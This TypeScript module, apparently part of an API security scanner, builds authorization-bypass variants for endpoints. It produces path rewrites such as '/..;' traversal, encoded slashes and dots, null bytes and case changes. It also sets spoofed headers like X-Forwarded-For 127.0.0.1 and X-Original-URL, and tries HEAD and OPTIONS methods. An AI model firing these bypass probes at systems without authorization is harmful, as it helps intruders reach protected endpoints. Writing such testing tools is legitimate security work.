import { BypassConfig, BypassVariant, EndpointSpec, HttpMethod } from './types';

export const DEFAULT_BYPASS_PATH_VARIANTS = [
  'trailing-slash',
  'duplicate-slash',
  'case',
  'semicolon',
  'suffix-json',
  'encoded-slash',
  'dot-segment',
  'path-traversal',
  'encoded-dot',
  'null-byte',
];

export const DEFAULT_BYPASS_HEADERS: Record<string, string> = {
  'x-forwarded-for': '127.0.0.1',
  'x-real-ip': '127.0.0.1',
  'x-client-ip': '127.0.0.1',
  'x-forwarded-host': 'localhost',
  'x-original-url': '{path}',
  'x-rewrite-url': '{path}',
  'x-http-method-override': 'GET',
  'x-forwarded-proto': 'https',
  forwarded: 'for=127.0.0.1;proto=https;host=localhost',
};

export const DEFAULT_BYPASS_METHODS: HttpMethod[] = ['head', 'options'];

function isPlaceholder(segment: string): boolean {
  return segment.includes('{') || segment.includes('}');
}

function withTrailingSlash(path: string): string | undefined {
  if (path === '/' || path.endsWith('/')) return undefined;
  return `${path}/`;
}

function withDuplicateSlash(path: string): string | undefined {
  if (!path.startsWith('/') || path.startsWith('//')) return undefined;
  return `/${path}`;
}

function withCaseChange(path: string): string | undefined {
  const changed = path
    .split('/')
    .map((segment) => (isPlaceholder(segment) ? segment : segment.toUpperCase()))
    .join('/');
  return changed === path ? undefined : changed;
}

function appendToLastSegment(path: string, suffix: string): string | undefined {
  const match = /\/([^/]+)$/.exec(path);
  if (!match || isPlaceholder(match[1])) return undefined;
  return path.replace(/\/([^/]+)$/, `/$1${suffix}`);
}

function encodeLastSlash(path: string): string | undefined {
  const match = /\/([^/]+)$/.exec(path);
  if (!match || isPlaceholder(match[1])) return undefined;
  return path.replace(/\/([^/]+)$/, '%2F$1');
}

function withDotSegment(path: string): string | undefined {
  if (!path.startsWith('/')) return undefined;
  return `/.${path}`;
}

function withPathTraversal(path: string): string | undefined {
  if (!path.startsWith('/')) return undefined;
  return `/..;${path}`;
}

function withEncodedDot(path: string): string | undefined {
  if (!path.startsWith('/')) return undefined;
  return `/%2e${path}`;
}

function withNullByte(path: string): string | undefined {
  if (!path || path.endsWith('/')) return undefined;
  return `${path}%00`;
}

function pathVariant(name: string, path: string): string | undefined {
  switch (name) {
    case 'trailing-slash':
      return withTrailingSlash(path);
    case 'duplicate-slash':
      return withDuplicateSlash(path);
    case 'case':
      return withCaseChange(path);
    case 'semicolon':
      return appendToLastSegment(path, ';.json');
    case 'suffix-json':
      return appendToLastSegment(path, '.json');
    case 'encoded-slash':
      return encodeLastSlash(path);
    case 'dot-segment':
      return withDotSegment(path);
    case 'path-traversal':
      return withPathTraversal(path);
    case 'encoded-dot':
      return withEncodedDot(path);
    case 'null-byte':
      return withNullByte(path);
    default:
      return undefined;
  }
}

function pathVariants(endpoint: EndpointSpec, config?: BypassConfig): BypassVariant[] {
  const names = config?.pathVariants ?? DEFAULT_BYPASS_PATH_VARIANTS;
  const seen = new Set<string>([endpoint.pathTemplate]);
  const variants: BypassVariant[] = [];

  for (const name of names) {
    const path = pathVariant(name, endpoint.pathTemplate);
    if (!path || seen.has(path)) continue;
    seen.add(path);
    variants.push({
      name: `path:${name}`,
      description: `rewrite path to ${path}`,
      path,
    });
  }

  return variants;
}

function headerVariants(endpoint: EndpointSpec, config?: BypassConfig): BypassVariant[] {
  const headers = config?.headers ?? DEFAULT_BYPASS_HEADERS;
  return Object.entries(headers)
    .filter(([name, value]) => name.trim() && value !== undefined)
    .map(([name, value]) => {
      const resolved = value
        .replace(/\{path\}/g, endpoint.pathTemplate)
        .replace(/\{method\}/g, endpoint.method.toUpperCase());
      return {
        name: `header:${name.toLowerCase()}`,
        description: `send ${name}: ${resolved}`,
        headers: { [name]: resolved },
      };
    });
}

function methodVariants(endpoint: EndpointSpec, config?: BypassConfig): BypassVariant[] {
  if (endpoint.method !== 'get') return [];
  const methods = config?.methods ?? DEFAULT_BYPASS_METHODS;
  return methods
    .filter(method => method !== 'get')
    .map(method => ({
      name: `method:${method}`,
      description: `send ${method.toUpperCase()} instead of GET`,
      method,
    }));
}

export function bypassVariants(endpoint: EndpointSpec, config?: BypassConfig): BypassVariant[] {
  return [
    ...pathVariants(endpoint, config),
    ...headerVariants(endpoint, config),
    ...methodVariants(endpoint, config),
  ];
}
